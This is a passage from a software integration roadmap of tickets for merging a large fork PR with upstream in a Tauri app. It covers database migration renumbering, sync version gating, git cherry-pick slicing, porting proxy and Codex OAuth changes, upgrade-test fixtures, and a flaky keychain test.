**Proposal.** In src-tauri/src/database/schema.rs (merged tree): (a) give upstream's migrate_v15_to_v16/v16_to_v17/v17_to_v18 the numbers 16-18. (b) Renumber PR #1's 13 migrations (old 16..27) to 19..31, keeping names and checksums. Add a lineage pre-pass in apply_schema_migrations_on_conn before the backfill loop: if the ledger has name='request_log_dedup_flag_and_index_trim' at version 16, map old version->name and rewrite ledger versions/user_version, then run upstream's v16-v18 bodies, which are idempotent (IF NOT EXISTS / add_column_if_missing). If user_version is in 16..18 and the ledger is absent, probe pragma table_info(session_log_sync) for last_byte_offset and sqlite_master for session_usage_dedup to confirm upstream lineage. (c) Have warn_on_ledger_mismatch (or a new verify_expected_columns) check proxy_request_logs.dedup_hidden etc. and re-run the add_column_if_missing helpers. (d) Mark the renumbered PR #1 layout breaks_sync:true so SYNC_DB_COMPAT_VERSION becomes 7. (e) Tests: open an upstream-v18 fixture DB and a PR #1-v27 fixture DB with the merged binary, then assert every column/table exists and that usage queries run.

**Also covers**

- I1-01: Rebase PR #1's schema migrations after upstream v16-v18 before any fork release
- P4-01: Renumber PR1 schema v16-v18 so upstream v3.18-v3.20 databases migrate correctly
- I1-04: Keep user_version on upstream numbering and track fork-only migrations by name

**Acceptance criteria**

- [ ] Fixture DBs for main v15, upstream v16/v17/v18 and PR #1 v27 all migrate to the same sqlite_master (excluding sqlite_sequence) as a fresh install, and the ledger matches the tables and columns actually present
- [ ] Usage dashboard queries and session-log sync tests pass on every fixture
- [ ] SQL import, .db restore and sync-snapshot import of an upstream v18 dump produce the fresh-install schema
- [ ] A unit test fails when a fork migration number falls inside upstream's numbering range or two entries share a version
- [ ] Opening a database written by upstream v3.20.3 (user_version 18) runs every fork-only migration; dedup_hidden and its triggers exist afterwards.
- [ ] Fixture DBs with upstream user_version 16, 17 and 18 open in the fork with dedup_hidden, the byte-cursor columns and all PR1 indexes present, and usage summary and session ingest queries succeed
- [ ] A fresh fork install has user_version equal to upstream's SCHEMA_VERSION.

Sources: I2-01 (verified:confirmed), I1-01 (verified:confirmed), P4-01 (finder-reported), I1-04 (verified:partially) · previous roadmap: DB-07, DB-08, DB-32, PERF-08, SESS-28

### CCS-003 — Keep PR #1 snapshots off the db-v6 sync path; check writer schema version before applying

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort S · applies to `integration`

Status: main **not-applicable** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-002

Ticket status (2026-12-16): **done**. First fork migration (v19) is breaks_sync, so fork snapshots use the db-v7 path, derived from the registry flag; comments updated (S06, S11, S29).

**Problem.** Scenario: a laptop on a fork build and a desktop on official v3.20.x or v3.17.0 share one WebDAV/S3 remote. After the fork's first upload, every download on the official machine fails with 'database version too new (27)'. The official machine can still upload snapshots, and the fork then imports them through the broken path from the migration finding. Sync stays silently broken on one device.

**Verification notes.** SYNC_DB_COMPAT_VERSION = SYNC_DB_COMPAT_AT_BASELINE (6) + the number of breaks_sync migrations after the baseline (schema.rs:47,261-272@pr1). No registry entry sets breaks_sync: true (only a doc comment at line 46 mentions it), so the remote path stays db-v6, the same as main and upstream (sync_protocol.rs:27@main and :30@upstream DB_COMPAT_VERSION=6). The fork dump writes PRAGMA user_version={user_version} (backup.rs:1310-1318@pr1), i.e. 27. Main's import (backup.rs:118-126 -> schema.rs:421-427) and upstream's (backup.rs:201-224 -> schema.rs:450-455) run the dump into a temp DB and then reject version > SCHEMA_VERSION. The comments at schema.rs:2053/2068/2130@pr1 claim sync compatibility. sync_protocol.rs:285@pr1 refuses only newer generations (DB-32).

**Evidence**

- `src-tauri/src/database/schema.rs:2053` @pr1 — Comment says older clients import new columns as unknown so sync stays compatible. Same claim at 2068 and 2130.
- `src-tauri/src/database/backup.rs:1318` @pr1 — Sync dump writes PRAGMA user_version (27).
- `src-tauri/src/services/sync_protocol.rs:285` @pr1 — Only newer generations are refused. All fork migrations are breaks_sync: false, so uploads stay on db-v6.
- `src-tauri/src/database/schema.rs:421` @main — v3.17.0 refuses an imported user_version above 15.
- `src-tauri/src/database/schema.rs:765` @pr1 — importer rejects user_version > SCHEMA_VERSION
- `src-tauri/src/database/schema.rs:183` @pr1 — v17..v27 are all breaks_sync: false (183-253), so SYNC_DB_COMPAT_VERSION stays 6
- `src-tauri/src/database/schema.rs:2131` @pr1 — doc claims older clients import new columns (also 2053, 2089, 2113)

**Proposal.** Option (b) is the quickest safe fix: set breaks_sync: true on the first post-baseline fork migration that changes tables (in the renumbered chain from I1-01), so SYNC_DB_COMPAT_VERSION becomes 7 and uploads go to db-v7. Option (a) depends on I1-04. In both cases, update the doc comments at schema.rs:2053, 2068 and 2130. Map sync.manifest_db_version_incompatible and the 'database version too new' import error to a localized 'remote written by a newer client' message in the sync panel. Test: a fork dump must be importable by a replica of upstream's import rules (user_version <= 18), or must be written under a db-v path other than db-v6.

**Also covers**

- P4-03: Check the writer's schema version up front and stop marking schema bumps sync-compatible

**Acceptance criteria**

- [ ] Test: either a fork snapshot imports under upstream v3.20.3 import rules, or it is written to a path such peers never read.
- [ ] The sync panel shows a specific message when the remote generation is newer.
- [ ] The comments at schema.rs 2053/2068/2130 match the real behaviour.
- [ ] Test: a v27 dump checked by a reader whose max schema is 26 is either refused by validate_manifest_compat without downloading artifacts, or imports successfully under the chosen policy

Sources: I1-03 (verified:confirmed), P4-03 (finder-reported) · previous roadmap: DB-32

### CCS-004 — Re-land PR #1 as ~40 stacked slices of whole first-parent steps (cherry-pick -m 1, --no-ff)

`improve` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort L · applies to `integration`

Status: main **not-checked** · PR #1 **not-applicable** · cray not-checked · upstream not-checked · depends on CCS-001, CCS-002

Ticket status (2026-12-16): **done**. 97 of 99 PR #1 first-parent steps landed as 37 no-ff slice merges S01-S37 with PR1-Steps trailers; steps 89 and 99 (STATUS.md snapshots) dropped and documented in README section 9.

**Problem.** Cherry-picking the 495 non-merge commits in a new order silently drops the 25 resolutions: compile errors at best, reverted fixes at worst. A 564-commit PR cannot be reviewed, bisected or partly reverted.

**Verification notes.** Headline numbers verified: 564 commits, 495 non-merge, 69 merges, 99 first-parent steps, and 1478 files +198768/-56814 vs origin/main. Recomputing merge-tree for each merge's parents and comparing with the committed tree gives exactly 25 merges with hand-made resolutions, and b17000661 is +480/-1033 as stated. The per-merge file counts are wrong, though. Committed tree vs merge-tree result differs in 24 files for 02315fa03 (12 conflicted), not 36; 5 for 510afe3ea, not 12; 7 for c370702e6; 3 for 629c46a99; and 3 for 7341d3b67, not 9 each. CONTRIBUTING.md:92 and :124@pr1 say what is quoted. The proposed method works: cherry-pick -m 1 of a first-parent merge replays the diff from parent 1 to the merge, resolutions included.

**Evidence**

- `CONTRIBUTING.md:92` @pr1 — Keep PRs focused: one feature or fix per PR.
- `CONTRIBUTING.md:124` @pr1 — Large, sprawling, multi-topic PRs will be closed.
- `src-tauri/src/services/mcp.rs:251` @pr1 — c56330494: skips no-op saves in the startup MCP import (CFG-40).
- `src-tauri/src/adapters/external_import.rs:247` @pr1 — 83960008d: json5 replaced by json_five after the dependency swap.
- `scripts/roadmap-status.mjs:72` @pr1 — Skips every commit whose subject starts with 'Merge '.
- `CONTRIBUTING.md:101` @pr1 — PR checklist: update all four locale files.
- `src-tauri/src/commands/bindings.rs:255` @pr1 — Staleness test fails if src/lib/bindings.ts is not regenerated (CI step at ci.yml:232).
- `scripts/roadmap-status.mjs:23` @pr1 — BASE is hard-coded to 613fef7.
- `src-tauri/Cargo.toml:74` @pr1 — axum 0.8
- `src-tauri/Cargo.toml:98` @pr1 — rusqlite 0.41

**Proposal.** For n in 1..99: git push origin <fp_n>:refs/archive/pr1/step-NN (list from git log --first-parent --format=%H origin/main..9536d08 | tac). Train rerere: contrib/rerere-train.sh origin/main..9536d08. For each slice: git switch -c slice/X main, then per step git cherry-pick -m 1 <merge> (plain cherry-pick for single-parent steps like 2500858b8, c56330494, b402efaea, 83960008d). Amend to add Roadmap: trailers. The 25 resolution-carrying merges are 5d93098bb 310a2346a 1d2a8efa6 02315fa03 c86533496 76f4ec31c 0496d392e 46ba2b527 b8bee03d1 c9826d3f6 510afe3ea ef3ce1c4c b17000661 c2cc93050 361c91a2c 087c9657d c370702e6 25a6aca8b 629c46a99 7341d3b67 a8cba3422 444ed5999 e03887c45 9de4ccfcd f51eaa09d.

**Also covers**

- I1-12: Keep the three 'Merge'-titled fixup commits inside their slices
- I1-18: Carry each slice's own i18n keys, regenerated bindings and lockfiles
- I1-23: Regenerate STATUS.md from slice trailers instead of carrying its four commits
- I2-16: Land PR #1's dependency upgrades on upstream code as the first integration slice

**Acceptance criteria**

- [ ] Each slice PR lists its source steps and passes every CI job on its own.
- [ ] The final tree differs from upstream merged into 9536d08 only in documented, intentional deltas.
- [ ] Any slice can be reverted with git revert -m 1 and CI stays green.
- [ ] Archive refs exist for all 99 first-parent steps.
- [ ] After F2, the startup test shows that a second MCP import writes nothing.
- [ ] Every slice passes i18n:check, the bindings staleness test and the MSW contract test.
- [ ] The script on landed main reproduces 684 DONE, 41 ALREADY-DONE, 20 PARTIAL and 29 SKIPPED, or documents the differences.

Sources: I1-05 (verified:partially), I1-12 (verified:confirmed), I1-18 (verified:confirmed), I1-23 (verified:confirmed), I2-16 (verified:confirmed) · previous roadmap: CFG-40, DB-14, TEST-05

### CCS-005 — Port upstream's 16 services/proxy.rs commits into PR #1's split takeover modules

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort XL · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. services/proxy.rs split re-run on upstream's current file and upstream's changes ported into the split modules (S03, S07, S17, S23, S25, S27, S30, S34-S36). The port ledger is in the slice merge messages and integration reports, not under docs/.

**Problem.** Leaving both files fails to compile (E0761: module found at two paths). Resolving toward PR #1 by deleting proxy.rs silently throws away about 3.5k lines of upstream behaviour with no conflict marker, including: Codex login preservation on restore (#6277); managed-account bindings during takeover; requires_openai_auth stamping that matches the live login; the proxy URL fix when model_provider is omitted (#7263); Pi/Grok takeover; and exposing Opus 5/Sonnet 5 in takeover (#5882).

**Verification notes.** git log --no-merges origin/main..upstream -- services/proxy.rs lists exactly the 16 cited commits. The file is 7215 lines on main and 10757 upstream. PR #1's services/proxy/{mod,takeover,restore,hot_switch,live_io,claude_fields,error}.rs total 3444 lines. merge-tree PR #1 x upstream gives tree fcc4e9483 with 'CONFLICT (modify/delete): src-tauri/src/services/proxy.rs deleted in ...compassionate-curie... and modified in ...review-upstream...', leaving upstream's copy next to services/proxy/mod.rs, which is a Rust module ambiguity error. Upstream functions are at proxy.rs:3296 preserve_codex_auth_in_backup, :3350 preserve_codex_oauth_login_on_restore and :61 CodexAuthFileSnapshot. 11317c628 (#7210) fixes the WHERE-less global update_proxy_config. PR #1 dao/proxy.rs:473-495 already updates only listen_address/listen_port/enable_logging (DB-37 DONE), so skipping it except for its regression tests is correct.

**Evidence**

- `src-tauri/src/services/proxy.rs:3350` @upstream — preserve_codex_oauth_login_on_restore (#6277)
- `src-tauri/src/services/proxy.rs:3296` @upstream — preserve_codex_auth_in_backup
- `src-tauri/src/services/proxy/mod.rs:1` @pr1 — split module; merge-tree keeps both services/proxy.rs and services/proxy/mod.rs
- `src-tauri/src/services/proxy/restore.rs:64` @pr1 — restore path that needs the #6277 logic
- `src-tauri/src/services/proxy.rs:1` @upstream — 10,757 lines upstream vs 7,215 on main

**Proposal.** Delete services/proxy.rs in the merge. For each of the 16 SHAs, run git show <sha> -- src-tauri/src/services/proxy.rs and apply the hunks to the owning PR #1 module: restore paths -> restore.rs/live_io.rs (d2b070c96); takeover TOML -> hot_switch.rs (2cd400645, 99f9dd2ca, cbb791277); Claude model fields -> claude_fields.rs (38cfafdc1); OAuth/account routing -> takeover.rs (a2e22f330, c2ec78dd4, 0455a92c1); Pi/Grok/xAI app arms -> mod.rs/takeover.rs. Make one commit per SHA with a 'Port-of: <sha>' trailer. For 11317c628, port only the two regression tests. I2-09 is the d2b070c96 row of this list.

**Also covers**

- P5-11: Port upstream's 16 services/proxy.rs commits into PR #1's split proxy modules

**Acceptance criteria**

- [ ] Only services/proxy/mod.rs exists and the crate builds
- [ ] Every upstream services/proxy.rs test name exists and passes in the split modules, or is listed as dropped with a reason
- [ ] A port ledger maps each of the 16 upstream commits to the PR #1 commit that ported it
- [ ] Each of the 16 upstream commits is listed with its target module and the ported test

Sources: I2-06 (verified:confirmed), P5-11 (finder-reported)

### CCS-006 — Port upstream proxy fixes, routes and official-Codex rules into PR #1 pipeline stages via a port map

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort XL · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream fixed · depends on CCS-004

Ticket status (2026-12-16): **partial**. Upstream forwarder/handler changes ported into the pipeline stages (S19, S20, S23): official-Codex no-failover, Alpha Search/Images routing, Moonshot/xAI compat, one bounded decompression API; routes use axum 0.8 {*path}. Remaining: commit the S19 port map as docs/integration/proxy-port-map.md and add an explicit router-construction test.

**Problem.** Without the port: (1) Claude Desktop's availability probe (max_tokens=1) routed to a strict Responses upstream gets HTTP 400, and the mapped model shows as unavailable. (2) DeepSeek chat usage records no cache hits, so cost is overstated. (3) Codex image-generation and Alpha Search requests to the local proxy return 404. (4) Moonshot/Kimi rejects Codex Desktop tool schemas that have $ref siblings. Separately, copying upstream's route lines verbatim makes the proxy panic at startup.

**Verification notes.** git diff --name-status shows exactly 5 added upstream proxy files (transform_codex_chat_moonshot_schema.rs, transform_codex_responses_namespace.rs, transform_codex_responses_xai_sanitize.rs, xai_oauth_auth.rs, tool_media.rs). In merge tree fcc4e94: forwarder.rs has 14 conflict hunks and 2654 lines, handlers.rs 12 hunks and 467 lines, server.rs 1 hunk and 1029 lines, for a total of 4150. PR #1 transform_responses.rs:215-217 copies max_tokens verbatim, while upstream has RESPONSES_MIN_MAX_OUTPUT_TOKENS=16 (6e4b0e6e2 #7287). prompt_cache_hit_tokens is absent from PR #1's proxy/ and present in upstream usage/parser.rs (46f19a158 #6126). Upstream server.rs:359-383 adds /alpha/search and /images/* routes, and :397-400 still uses '/*path'. PR #1 Cargo has axum 0.8, and the server.rs:736 test documents the panic on the old syntax. Minor corrections: bdeaac759 (#5681) is +10041/-1691 over 9 files, but streaming_responses.rs is +6179 (not +7489). The Images work is 17be90925 (#7036) plus e724270db/e09827993 (#7177). The Moonshot rewrite is PR #6863 (db41d7018), with #6867 the issue cited in a comment. #6941 d8065cc62, #7024 872ec775b and #7132 db3461280 exist.

**Evidence**

- `src-tauri/src/proxy/providers/transform_responses.rs:217` @pr1 — max_tokens copied verbatim; no 16-token floor (#7287)
- `src-tauri/src/proxy/usage/parser.rs:12` @pr1 — no prompt_cache_hit_tokens (#6126)
- `src-tauri/src/proxy/forwarder.rs:1015` @pr1 — request-body rewrite site; upstream's checks need a pipeline stage
- `src-tauri/src/proxy/server.rs:427` @pr1 — build_router has no Images/Alpha Search routes; axum 0.8 syntax
- `src-tauri/src/proxy/forwarder.rs:49` @pr1 — validate_codex_official_authorization only checks that the header is present and not a placeholder
- `src-tauri/src/proxy/forwarder.rs:1381` @pr1 — official route: only AuthError/401/403 are non-retryable; 429/5xx/timeouts fail over
- `src-tauri/src/proxy/forwarder.rs:2537` @main — same rule as PR1
- `src-tauri/src/proxy/forwarder.rs:2781` @upstream — every official-route error is NonRetryable; xAI OAuth AuthError is NonRetryable (L2789)
- `src-tauri/src/proxy/pipeline/endpoint.rs:88` @pr1 — resolve_upstream_target has no Codex standalone endpoint handling
- `src-tauri/src/proxy/pipeline/body.rs:139` @pr1 — transform_request_body has no Moonshot $ref or xAI compat step

**Proposal.** Keep a port-map file (docs/integration/proxy-port-map.md) with one row per upstream SHA touching proxy/: the commits above plus the 5 new files. Add pipeline/body.rs with fn apply_request_compat_rewrites(route, provider, &mut body), called next to media prevention in forwarder.rs (~1015), and move the xAI namespace flatten/sanitize and Moonshot $ref->allOf calls there. Add Route variants AlphaSearch/ImagesGenerations/ImagesEdits in pipeline/endpoint.rs and register them in server.rs with axum 0.8 '{*path}' syntax. Port the #7287 clamp into transform_responses.rs and #6126 into usage/parser.rs. Add upstream fixtures to the PRODUCT-04 conformance suite.

**Also covers**

- P3-02: Port upstream official-Codex rules: no failover on any error plus account-binding check
- P3-04: Port upstream Codex request shaping (standalone endpoints, Moonshot, [1M]) into stages
- P3-18: Reconcile duplicate body-limit and decompression APIs with upstream before merging

**Acceptance criteria**

- [ ] Every upstream proxy commit since main appears in the port map with a destination commit or an explicit reason for dropping it
- [ ] Upstream proxy unit tests pass in the integrated tree: clamp, DeepSeek cache tokens, Moonshot schema, xAI sanitize, Images/Alpha Search routing
- [ ] A router test registers all routes under axum 0.8 without a panic
- [ ] Any error on an official Codex route aborts without trying another provider (unit test)
- [ ] Codex /alpha/search, /images/generations and /images/edits resolve to the same URLs as upstream, with and without full URL
- [ ] One decompression API with explicit limits at every call site

Sources: I2-07 (verified:confirmed), P3-02 (finder-reported), P3-04 (finder-reported), P3-18 (finder-reported)

### CCS-007 — Port Codex 0.149 config-only writes into the Codex adapter; drop the preserve-auth default flip

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort XL · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream fixed · depends on CCS-004

Ticket status (2026-12-16): **done**. Upstream Codex 0.149 config-only writes kept in the Codex adapter; preserve-official-auth default back to off (CFG-38 reverted), login backed up before removal (S03-S36, decision 2).

**Problem.** Two failure scenarios. (a) An upgrading user whose settings.json holds preserveCodexOfficialAuthOnSwitch=false switches Codex to a third-party provider. PR #1 writes the key only into auth.json, and config.toml has no experimental_bearer_token. Codex >= 0.149 then either sends no provider key (401) or resolves auth.json through the requires_openai_auth fallback. (b) Takeover of a provider whose config uses model_provider = 'openai', or names a provider that has no table. update_codex_toml_field creates [model_providers.openai] or a nameless table, and Codex >= 0.148 refuses to load config.toml at all, while cc-switch reports the switch as successful.

**Verification notes.** None of plan_codex_live_write, preflight_codex_live_write, preflight_codex_provider_table_conflicts, migrate_stale_reserved_provider_tables or backfill_codex_custom_provider_names exists anywhere in PR #1's src-tauri. They exist upstream (codex_config.rs:2927, 3025, 3816). The cited upstream commits exist with the described subjects. PR #1 codex_config.rs:1883-1903 writes auth via write_codex_live_atomic(auth, config_text) for a third-party provider when preserve=false. Correction to the evidence text: that path writes the key to auth.json and the raw config.toml without an experimental_bearer_token, not 'to both'. The location note is correct, and this is exactly what Codex 0.149 breaks. update_codex_toml_field (2041-2044) creates a bare [model_providers.<id>] table with no name, and takeover calls it (hot_switch.rs:625-628). main settings.rs:382-383 is #[serde(default)] without skip_serializing, so false was persisted. PR #1 settings.rs:417-422 defaults to true but honours an explicit false. codex_config.rs grew 3497 -> 8317 lines over 30 upstream commits, and PR #1 has 5 non-merge commits on it (d3188d770 TEST-29, 70103f378 CFG-38/15/27/33, 01b4f40b5 CFG-12, a4a22de11 CFG-31, 7a9600091 CFG-04). PR #1's codex_config.rs is now 2127 lines plus codex_config/tests.rs.

**Evidence**

- `src-tauri/src/codex_config.rs:1883` @pr1 — third-party + preserve=false writes the key into auth.json only
- `src-tauri/src/codex_config.rs:1903` @pr1 — write_codex_live_atomic: config.toml gets no experimental_bearer_token
- `src-tauri/src/codex_config.rs:2044` @pr1 — update_codex_toml_field creates a bare [model_providers.<id>] table (no name; reserved ids included)
- `src-tauri/src/services/proxy/hot_switch.rs:625` @pr1 — takeover rewrites base_url/wire_api through update_codex_toml_field
- `src-tauri/src/settings.rs:421` @pr1 — serde default_true on preserve_codex_official_auth_on_switch; Default is true at line 581.
- `src-tauri/src/codex_config.rs:184` @pr1 — Journal of the previous auth.json and config.toml bytes (two-file write).
- `src-tauri/src/settings.rs:537` @upstream — Upstream default stays false.
- `src-tauri/src/codex_config.rs:235` @upstream — Upstream snapshot/transaction model for auth.json (OAuth accounts).
- `src-tauri/src/codex_config.rs:1868` @pr1 — write_codex_live_for_provider: dual write plus CFG-38 backup
- `src-tauri/src/codex_config.rs:236` @pr1 — write_codex_live_atomic journal

**Proposal.** Resolve codex_config.rs from upstream's version. Re-apply the PR #1 commits listed above, moving TEST-29's split onto upstream's test module. Change CodexAdapter::write_live (adapters/codex.rs:59-82) to call upstream's preflight_codex_live_write and plan_codex_live_write before write_codex_provider_live_with_catalog. Route hot_switch.rs's takeover TOML edits through upstream's helpers so name/wire_api/reserved-id rules apply. Migrate preserve_codex_official_auth_on_switch=false users with a one-time notice. Port upstream's 0.148/0.149 golden tests.

**Also covers**

- I1-06: Resolve Codex auth onto upstream's config-only writes; drop CFG-38's default-true flip
- P5-12: Reconcile PR #1's two-file Codex journal with upstream's config-only auth
- I2-09: Keep a live Codex ChatGPT login when restoring a takeover backup

**Acceptance criteria**

- [ ] For every combination of preserve on/off, official/third-party and takeover on/off, third-party keys appear only as a provider-scoped experimental_bearer_token and never in auth.json
- [ ] Every write path emits named, non-reserved provider tables, and a stale [model_providers.openai] is migrated without losing data
- [ ] Upstream codex_config tests for the 0.148/0.149 load rules pass
- [ ] Switch preflight rejects table combinations that 0.149 cannot load before the current provider changes
- [ ] One Codex write path remains; tests cover switching between ChatGPT login and a third-party key in both directions, including a crash mid-switch.
- [ ] A third-party Codex switch never writes OPENAI_API_KEY into auth.json
- [ ] Test: live auth.json with ChatGPT tokens plus an API-key backup -> after restore, auth.json is unchanged and config.toml carries the backup key as experimental_bearer_token

Sources: I2-04 (verified:confirmed), I1-06 (verified:confirmed), P5-12 (finder-reported), I2-09 (verified:confirmed) · previous roadmap: CFG-15, CFG-27, CFG-33, CFG-38

### CCS-008 — Rebuild the Codex OAuth auth stage on upstream's multi-account manager; send the workspace id

`fix` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort M · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream fixed · depends on CCS-004, CCS-007

Ticket status (2026-12-16): **done**. Codex OAuth auth stage built on upstream's multi-account CodexOAuthState/XaiOAuthState; workspace id sent as chatgpt-account-id (S19, S20, S21, S26, S30).

**Problem.** After a textual merge the crate fails to compile at auth.rs:104. The obvious fix (drop .read().await) compiles. But every Codex OAuth request bound to an account created by upstream's login flow then sends a random UUID as chatgpt-account-id, so ChatGPT rejects the request, or two accounts in the same workspace collapse into one (the bug #6780 fixed). Official Codex cards can also be chosen as failover targets, replaying a ChatGPT session against the wrong account.

**Verification notes.** PR #1 commands/codex_oauth.rs:16 is CodexOAuthState(pub Arc<RwLock<CodexOAuthManager>>), and pipeline/auth.rs:104 calls codex_state.0.read().await. Upstream commands/codex_oauth.rs:19 is Arc<CodexOAuthManager> (introduced by a2e22f330). auth.rs:117-121 returns the managed or default local id, and :68-69 pushes it verbatim into chatgpt-account-id. Upstream keys new accounts by Uuid::new_v4 (codex_oauth_auth.rs:1630) and maps them via chatgpt_account_id_for_account (:1339) before setting the header (forwarder.rs:1816-1824). Without porting, the merged build therefore either fails to compile (the .read() call) or, if patched naively, sends a local UUID as the workspace id. PR #1 forwarder.rs:49 validate_codex_official_authorization(headers) only checks for an empty or placeholder value. Upstream's version takes (headers, provider, expected_chatgpt_account_id, ...) at forwarder.rs:57. provider_supports_failover (upstream provider_router.rs:18-21, a2e22f330) has no equivalent in PR #1's provider_router.rs. pipeline/ does not exist upstream, so there is no conflict marker. Test commits c2ec78dd4 (#6780) and 6243e20ad (#6831) exist.

**Evidence**

- `src-tauri/src/proxy/pipeline/auth.rs:104` @pr1 — codex_state.0.read().await; upstream state is Arc<CodexOAuthManager>
- `src-tauri/src/proxy/pipeline/auth.rs:69` @pr1 — chatgpt-account-id header = local account id
- `src-tauri/src/proxy/forwarder.rs:49` @pr1 — official passthrough check only looks for the placeholder
- `src-tauri/src/proxy/provider_router.rs:74` @pr1 — failover queue can include official Codex cards
- `src-tauri/src/proxy/pipeline/auth.rs:49` @pr1 — codex_oauth_token returns the local managed account id, pushed as chatgpt-account-id at L68-70
- `src-tauri/src/proxy/pipeline/auth.rs:117` @pr1 — falls back to default_account_id(), also a local id
- `src-tauri/src/proxy/forwarder.rs:1816` @upstream — local account id is only for binding; the header uses chatgpt_account_id_for_account
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:675` @pr1 — remove_account drops the account, token and lock without waiting for an in-flight refresh
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:607` @pr1 — a refresh inserts the new access token without checking that the account still exists
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:535` @pr1 — cache-first lookup serves it afterwards

**Proposal.** In pr1 src-tauri/src/proxy/pipeline/auth.rs codex_oauth_token: use app.state::<CodexOAuthState>().0 (Arc<CodexOAuthManager>) directly. Resolve the managed or default id and return ProxyError::AuthError if there is none. Call chatgpt_account_id_for_account(id) for the header value and set upstream's Codex OAuth session headers. Add an XaiOAuth arm (port xai_oauth_auth.rs). In the codex_official_auth_passthrough branch (endpoint.rs:21), call upstream's 4-arg validate_codex_official_authorization. In provider_router.rs, filter the failover queue with provider_supports_failover. Port the #6780/#6831 tests.

**Also covers**

- P3-01: Send the ChatGPT workspace id, not the local account id, in pipeline chatgpt-account-id
- P3-11: Block Codex OAuth token refresh during account removal (adopt upstream lifecycle lock)

**Acceptance criteria**

- [ ] The integrated tree compiles against upstream's CodexOAuthState and XaiOAuthState
- [ ] Test: a provider bound to a UUID-keyed account sends that account's chatgpt_account_id, never the UUID
- [ ] Test: official Codex providers never appear among failover candidates
- [ ] Upstream's Codex OAuth isolation tests pass
- [ ] The outbound chatgpt-account-id equals the account's upstream workspace id, never the local key
- [ ] A test that removes an account while a mocked refresh is in flight leaves no cached token for that id

Sources: I2-05 (verified:confirmed), P3-01 (finder-reported), P3-11 (finder-reported)

### CCS-009 — Gate each fork pre-release on an upgrade/downgrade/mixed-peer sync test matrix

`improve` · **P0** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort M · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-checked · depends on CCS-002, CCS-003

Ticket status (2026-12-16): **partial**. By-name ledger and fixture tests for upstream v18 and old-fork v27 databases exist (S06-S37). Remaining: a CI job running the five upgrade/downgrade/mixed-peer scenarios headless, a pre-release checklist entry requiring it, and the 20-VACUUM backup test.

**Problem.** The upgrade from an official build, a downgrade, and mixed-version sync are exactly where PR #1 breaks, and none of them is exercised before release.

**Verification notes.** BackupKind::PreMigration exists (backup.rs:134@pr1) and is taken before migrations (database/mod.rs:270-272@pr1). Migration tests build schemas synthetically: schema.rs:2877 '// v15 形态' drops dedup_hidden from a freshly built table. src-tauri/tests has fixtures only for proxy goldens, and no test sets user_version=18 or loads a real-release DB. So the upgrade-from-official, downgrade and mixed-peer scenarios of I1-01/I1-03/I1-19 are untested.

**Evidence**

- `src-tauri/src/database/backup.rs:135` @pr1 — BackupKind::PreMigration (db_premigration_*) is the only downgrade path.
- `src-tauri/src/database/schema.rs:2877` @pr1 — Migration tests build a synthetic v15 shape, not a database from a real release.
- `src-tauri/src/database/mod.rs:539` @pr1 — the VACUUM rebuild also takes PreMigration backups
- `src-tauri/src/database/backup.rs:157` @pr1 — PreMigration backups rotate within their own pool
- `src-tauri/src/database/mod.rs:123` @main — v3.17.0 runs create_tables before the version check
- `src-tauri/src/database/schema.rs:228` @main — recreates idx_request_logs_status, which PR1 v23 drops

**Proposal.** Add src-tauri/tests/fixtures/db/v3.17.0.db (user_version 15) and v3.20.3.db (18), plus settings.json samples with plaintext webdav/s3 credentials and a Codex auth.json. Add an integration test file, src-tauri/tests/upgrade_matrix.rs, covering: fresh install; open v15 fixture; open v18 fixture; dump the fork DB and import it under official rules (user_version <= 18); restore db_premigration_*; and a two-peer sync over an in-memory WebDAV mock in both directions. Run the Flatpak smoke separately in the flatpak workflow. Gate pre-release tags on this job.

**Also covers**

- P4-15: Pin the pre-upgrade backup and make a round-trip through older builds self-healing

**Acceptance criteria**

- [ ] Scrubbed fixtures are checked in.
- [ ] A CI job runs scenarios 1-5 headless.
- [ ] The pre-release checklist requires the matrix to be green.
- [ ] After 20 VACUUM rebuilds the pre-upgrade backup still exists

Sources: I1-09 (verified:confirmed), P4-15 (finder-reported)

### CCS-010 — Isolate the keychain CredentialStore in settings tests (red ubuntu job) and run a real Secret Service test in CI

`fix` · **P0** · M0 · track B (Release engineering and CI) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B01 (1c151d909, dfe28dbc4). CI keychain step still to be confirmed on a CI run.

**Problem.** PR #1's Rust test job fails intermittently, depending on thread scheduling. That blocks the merge and teaches reviewers to ignore red CI on the code that guards credential storage.

**Verification notes.** Reproduced from CI. CI run 41288726920, job 124796494939 (Backend Checks ubuntu-22.04) on 9536d08: 'settings::tests::settings_file_keeps_sync_credentials_in_keychain ... FAILED', panicked at src/settings.rs:1509:9 with left '' and right 'webdav-pass-123'; summary '3091 passed; 1 failed; 3 ignored' (the finding said 3090, a trivial miscount). The ARM64 ubuntu job ran the same tests and passed, so the failure depends on scheduling. Mechanism confirmed. settings.rs:804-810@pr1 save_settings_to_path calls sync_credentials::externalize_for_disk, which uses global() (sync_credentials.rs:267-270@pr1) over backend() (secrets/mod.rs:217-226@pr1, a OnceLock MemoryBackend under cfg!(test)). The non-serial tests at settings.rs:1438, 1467 and 1514@pr1 save settings with webdav_sync None. That hits the None arm (sync_credentials.rs:179-182), and remove() deletes the account because the serial test's store() put it in maybe_present (L126). The serial test's reload then gets Ok(None), clears the flag and leaves the value '' (L209-215). #[serial_test::serial] (L1482) only excludes other 